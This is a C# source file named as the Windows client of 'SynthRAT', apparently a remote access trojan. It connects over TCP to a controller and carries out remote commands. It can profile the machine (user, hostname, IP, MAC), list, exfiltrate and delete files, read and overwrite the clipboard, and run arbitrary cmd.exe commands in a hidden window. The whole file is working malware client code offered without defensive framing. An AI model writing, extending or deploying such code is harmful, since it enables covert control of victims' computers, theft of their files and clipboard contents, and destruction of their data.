// SynthRAT/windows/shared/Protocol.cs
using System;
using System.IO;
using System.Linq;
using System.Net.NetworkInformation;
using System.Net.Sockets;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;
using System.Threading.Tasks;

namespace SynthRAT
{
    /// <summary>
    /// Line-delimited TCP protocol compatible with RATService.java.
    /// Commands: "cmd|args" or JSON {"command":"cmd","args":"args"}
    /// Responses: "PREFIX|payload" or JSON {"command":"...","...":"..."}
    /// Large files: FILE_CHUNK|START|name|size / FILE_CHUNK|DATA|<b64> / FILE_CHUNK|END
    ///
    /// Clipboard is implemented via Win32 P/Invoke (user32/kernel32) — no
    /// dependency on System.Windows.Forms, so trimming is safe.
    /// </summary>
    public sealed class ProtocolClient : IDisposable
    {
        private readonly string _host;
        private readonly int _port;
        private TcpClient? _tcp;
        private StreamReader? _reader;
        private StreamWriter? _writer;
        private readonly object _writeLock = new();
        private volatile bool _running = true;

        // ── Win32 clipboard P/Invoke ─────────────────────────────────────
        [DllImport("user32.dll", SetLastError = true)]
        private static extern bool OpenClipboard(IntPtr hWndNewOwner);
        [DllImport("user32.dll", SetLastError = true)]
        private static extern bool CloseClipboard();
        [DllImport("user32.dll", SetLastError = true)]
        private static extern bool EmptyClipboard();
        [DllImport("user32.dll", SetLastError = true)]
        private static extern IntPtr GetClipboardData(uint uFormat);
        [DllImport("user32.dll", SetLastError = true)]
        private static extern IntPtr SetClipboardData(uint uFormat, IntPtr hMem);
        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern IntPtr GlobalAlloc(uint uFlags, UIntPtr dwBytes);
        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern IntPtr GlobalLock(IntPtr hMem);
        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool GlobalUnlock(IntPtr hMem);
        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern IntPtr GlobalFree(IntPtr hMem);

        private const uint CF_UNICODETEXT = 13;
        private const uint GMEM_MOVEABLE = 0x0002;

        public ProtocolClient(string host, int port) { _host = host; _port = port; }

        public async Task ConnectAsync(CancellationToken ct)
        {
            _tcp = new TcpClient { NoDelay = true };
            await _tcp.ConnectAsync(_host, _port, ct);
            var stream = _tcp.GetStream();
            _reader = new StreamReader(stream, new UTF8Encoding(false), false, 65536);
            _writer = new StreamWriter(stream, new UTF8Encoding(false), 65536) { AutoFlush = true, NewLine = "\n" };
        }

        public async Task RunAsync(CancellationToken ct)
        {
            while (_running && !ct.IsCancellationRequested)
            {
                string? line;
                try { line = await _reader!.ReadLineAsync(ct); }
                catch { break; }
                if (line == null) break;
                try { await DispatchAsync(line.Trim()); }
                catch (Exception ex) { await SendAsync("ERR|" + Escape(ex.Message)); }
            }
        }

        private async Task DispatchAsync(string line)
        {
            string cmd, args;
            if (line.StartsWith("{"))
            {
                try
                {
                    using var doc = System.Text.Json.JsonDocument.Parse(line);
                    cmd  = doc.RootElement.TryGetProperty("command", out var c) ? (c.GetString() ?? "").ToLowerInvariant() : "";
                    args = doc.RootElement.TryGetProperty("args", out var a) ? (a.GetString() ?? "") : "";
                }
                catch { (cmd, args) = SplitPipe(line); }
            }
            else { (cmd, args) = SplitPipe(line); }

            switch (cmd)
            {
                case "ping":          await SendAsync("PONG"); break;
                case "info":
                case "device_info":   await SendAsync("INFO|" + InfoJson()); break;
                case "storage_info":  await SendAsync("STORAGE_INFO|" + StorageInfoJson()); break;
                case "files_list":
                case "list_files":    await SendAsync("FILES|" + ListFiles(args)); break;
                case "file_get":
                case "download":      await SendFileAsync(args); break;
                case "file_delete":
                case "delete":        await SendAsync("FILE_DELETE|" + DeleteFile(args)); break;
                case "clipboard_get": await SendAsync("CLIPBOARD_GET|" + ClipboardGet()); break;
                case "clipboard_set": await SendAsync("CLIPBOARD_SET|" + ClipboardSet(args)); break;
                case "shell":
                case "exec":          await SendAsync("SHELL|" + Shell(args)); break;
                default:              await SendAsync("UNKNOWN_CMD|" + cmd); break;
            }
        }

        private static (string, string) SplitPipe(string line)
        {
            var idx = line.IndexOf('|');
            return idx < 0
                ? (line.Trim().ToLowerInvariant(), "")
                : (line.Substring(0, idx).Trim().ToLowerInvariant(), line.Substring(idx + 1));
        }

        public Task SendAsync(string line)
        {
            lock (_writeLock) { try { _writer!.WriteLine(line); } catch { } }
            return Task.CompletedTask;
        }

        private async Task SendFileAsync(string path)
        {
            try
            {
                if (!File.Exists(path)) { await SendAsync("FILE_GET|{\"success\":false,\"error\":\"not found\"}"); return; }
                var bytes = await File.ReadAllBytesAsync(path);
                var name = Path.GetFileName(path);
                await SendAsync($"FILE_CHUNK|START|{name}|{bytes.Length}");
                const int chunk = 32_768;
                for (int i = 0; i < bytes.Length; i += chunk)
                {
                    var slice = bytes.AsSpan(i, Math.Min(chunk, bytes.Length - i)).ToArray();
                    await SendAsync("FILE_CHUNK|DATA|" + Convert.ToBase64String(slice));
                    await Task.Delay(5);
                }
                await SendAsync("FILE_CHUNK|END");
            }
            catch (Exception e) { await SendAsync($"FILE_GET|{{\"success\":false,\"error\":\"{Escape(e.Message)}\"}}"); }
        }

        private static string Escape(string s) =>
            s.Replace("\\", "\\\\").Replace("\"", "\\\"").Replace("\r", "").Replace("\n", "\\n");

        // ═══════════════════════════════════════════════════════════════════
        //  ENRICHED InfoJson — everything the Windows INFO tab needs
        // ═══════════════════════════════════════════════════════════════════
        private static string InfoJson()
        {
            try
            {
                var os = Environment.OSVersion;

                // System drive info
                var sysDrive = Path.GetPathRoot(Environment.SystemDirectory) ?? "C:\\";
                DriveInfo? drive = null;
                try { drive = new DriveInfo(sysDrive); } catch { }

                // Physical RAM (total) — GC.GetGCMemoryInfo gives total available
                // physical memory on .NET 5+
                long totalRamBytes = 0;
                try
                {
                    var mem = GC.GetGCMemoryInfo();
                    totalRamBytes = mem.TotalAvailableMemoryBytes;
                }
                catch { }

                // Uptime since boot
                long uptimeSec = 0;
                try { uptimeSec = Environment.TickCount64 / 1000; } catch { }

                // Local IP — first up NIC with an IPv4 address
                string localIp = "";
                try
                {
                    foreach (var ni in NetworkInterface.GetAllNetworkInterfaces())
                    {
                        if (ni.OperationalStatus != OperationalStatus.Up) continue;
                        foreach (var ua in ni.GetIPProperties().UnicastAddresses)
                        {
                            if (ua.Address.AddressFamily == AddressFamily.InterNetwork)
                            {
                                localIp = ua.Address.ToString();
                                break;
                            }
                        }
                        if (!string.IsNullOrEmpty(localIp)) break;
                    }
                }
                catch { }

                // MAC — first up NIC with a physical address
                string mac = "";
                try
                {
                    foreach (var ni in NetworkInterface.GetAllNetworkInterfaces())
                    {
                        if (ni.OperationalStatus != OperationalStatus.Up) continue;
                        var addr = ni.GetPhysicalAddress();
                        if (addr != null && addr.GetAddressBytes().Length > 0)
                        {
                            mac = string.Join(":", addr.GetAddressBytes().Select(b => b.ToString("X2")));
                            break;
                        }
                    }
                }
                catch { }

                var sb = new StringBuilder();
                sb.Append('{');
                sb.Append("\"success\":true,");
                sb.Append("\"platform\":\"windows\",");
                sb.Append($"\"hostname\":\"{Escape(Environment.MachineName)}\",");
                sb.Append($"\"user\":\"{Escape(Environment.UserName)}\",");
                sb.Append($"\"domain\":\"{Escape(Environment.UserDomainName ?? "")}\",");
                sb.Append($"\"os\":\"{Escape(os.VersionString)}\",");
                sb.Append($"\"os_version\":\"{Escape(os.Version.ToString())}\",");
                sb.Append($"\"os_platform\":\"{Escape(os.Platform.ToString())}\",");
                sb.Append($"\"arch\":\"{Escape(RuntimeInformation.OSArchitecture.ToString())}\",");
                sb.Append($"\"process_arch\":\"{Escape(RuntimeInformation.ProcessArchitecture.ToString())}\",");
                sb.Append($"\"processor_count\":{Environment.ProcessorCount},");
                sb.Append($"\"user_interactive\":{(Environment.UserInteractive ? "true" : "false")},");
                sb.Append($"\"total_ram_bytes\":{totalRamBytes},");
                sb.Append($"\"uptime_seconds\":{uptimeSec},");
                sb.Append($"\"system_drive\":\"{Escape(sysDrive)}\",");
                if (drive != null && drive.IsReady)
                {
                    sb.Append($"\"system_drive_total_bytes\":{drive.TotalSize},");
                    sb.Append($"\"system_drive_free_bytes\":{drive.AvailableFreeSpace},");
                    sb.Append($"\"system_drive_format\":\"{Escape(drive.DriveFormat)}\",");
                    sb.Append($"\"system_drive_label\":\"{Escape(drive.VolumeLabel)}\",");
                }
                sb.Append($"\"local_ip\":\"{Escape(localIp)}\",");
                sb.Append($"\"mac\":\"{Escape(mac)}\"");
                sb.Append('}');
                return sb.ToString();
            }
            catch (Exception e)
            {
                return $"{{\"success\":false,\"error\":\"{Escape(e.Message)}\"}}";
            }
        }

        private static string StorageInfoJson()
        {
            var root = Path.GetPathRoot(Environment.SystemDirectory) ?? "C:\\";
            var info = new DriveInfo(root);
            return $"{{\"success\":true,\"drive\":\"{Escape(root)}\",\"total\":{info.TotalSize},\"free\":{info.AvailableFreeSpace}}}";
        }

        private static string ListFiles(string path)
        {
            try
            {
                if (string.IsNullOrWhiteSpace(path)) path = Environment.GetFolderPath(Environment.SpecialFolder.UserProfile);
                if (!Directory.Exists(path)) return "{\"success\":false,\"error\":\"not a directory\"}";
                var sb = new StringBuilder("{\"success\":true,\"path\":\"" + Escape(path) + "\",\"entries\":[");
                bool first = true;
                foreach (var e in Directory.EnumerateFileSystemEntries(path))
                {
                    if (!first) sb.Append(',');
                    first = false;
                    bool isDir = Directory.Exists(e);
                    long size = isDir ? 0 : new FileInfo(e).Length;
                    sb.Append($"{{\"name\":\"{Escape(Path.GetFileName(e))}\",\"dir\":{(isDir ? "true" : "false")},\"size\":{size}}}");
                }
                sb.Append("]}");
                return sb.ToString();
            }
            catch (Exception e) { return $"{{\"success\":false,\"error\":\"{Escape(e.Message)}\"}}"; }
        }

        private static string DeleteFile(string path)
        {
            try
            {
                if (File.Exists(path)) { File.Delete(path); return "{\"success\":true}"; }
                if (Directory.Exists(path)) { Directory.Delete(path, true); return "{\"success\":true}"; }
                return "{\"success\":false,\"error\":\"not found\"}";
            }
            catch (Exception e) { return $"{{\"success\":false,\"error\":\"{Escape(e.Message)}\"}}"; }
        }

        private static string ClipboardGet()
        {
            try
            {
                if (!OpenClipboard(IntPtr.Zero))
                    return "{\"success\":false,\"error\":\"open failed\"}";
                try
                {
                    var h = GetClipboardData(CF_UNICODETEXT);
                    if (h == IntPtr.Zero)
                        return "{\"success\":true,\"text\":\"\"}";
                    var p = GlobalLock(h);
                    if (p == IntPtr.Zero)
                        return "{\"success\":false,\"error\":\"lock failed\"}";
                    try
                    {
                        var text = Marshal.PtrToStringUni(p) ?? "";
                        return $"{{\"success\":true,\"text\":\"{Escape(text)}\"}}";
                    }
                    finally { GlobalUnlock(h); }
                }
                finally { CloseClipboard(); }
            }
            catch (Exception e) { return $"{{\"success\":false,\"error\":\"{Escape(e.Message)}\"}}"; }
        }

        private static string ClipboardSet(string args)
        {
            try
            {
                var idx = args.IndexOf('|');
                var text = idx < 0 ? args : args.Substring(0, idx);
                var bytes = Encoding.Unicode.GetBytes(text + "\0");
                var hGlobal = GlobalAlloc(GMEM_MOVEABLE, (UIntPtr)bytes.Length);
                if (hGlobal == IntPtr.Zero)
                    return "{\"success\":false,\"error\":\"alloc failed\"}";
                var p = GlobalLock(hGlobal);
                if (p == IntPtr.Zero)
                {
                    GlobalFree(hGlobal);
                    return "{\"success\":false,\"error\":\"lock failed\"}";
                }
                try { Marshal.Copy(bytes, 0, p, bytes.Length); }
                finally { GlobalUnlock(hGlobal); }

                if (!OpenClipboard(IntPtr.Zero))
                {
                    GlobalFree(hGlobal);
                    return "{\"success\":false,\"error\":\"open failed\"}";
                }
                try
                {
                    EmptyClipboard();
                    if (SetClipboardData(CF_UNICODETEXT, hGlobal) == IntPtr.Zero)
                    {
                        GlobalFree(hGlobal);
                        return "{\"success\":false,\"error\":\"set failed\"}";
                    }
                }
                finally { CloseClipboard(); }
                return "{\"success\":true}";
            }
            catch (Exception e) { return $"{{\"success\":false,\"error\":\"{Escape(e.Message)}\"}}"; }
        }

        private static string Shell(string command)
        {
            try
            {
                var psi = new System.Diagnostics.ProcessStartInfo
                {
                    FileName = "cmd.exe",
                    Arguments = "/c " + command,
                    RedirectStandardOutput = true,
                    RedirectStandardError = true,
                    UseShellExecute = false,
                    CreateNoWindow = true,
                };
                using var p = System.Diagnostics.Process.Start(psi)!;
                var output = p.StandardOutput.ReadToEnd() + p.StandardError.ReadToEnd();
                p.WaitForExit(30_000);
                return $"{{\"success\":true,\"output\":\"{Escape(output)}\"}}";
            }
            catch (Exception e) { return $"{{\"success\":false,\"error\":\"{Escape(e.Message)}\"}}"; }
        }

        public void Dispose()
        {
            _running = false;
            try { _writer?.Dispose(); } catch { }
            try { _reader?.Dispose(); } catch { }
            try { _tcp?.Close(); } catch { }
        }
    }
}
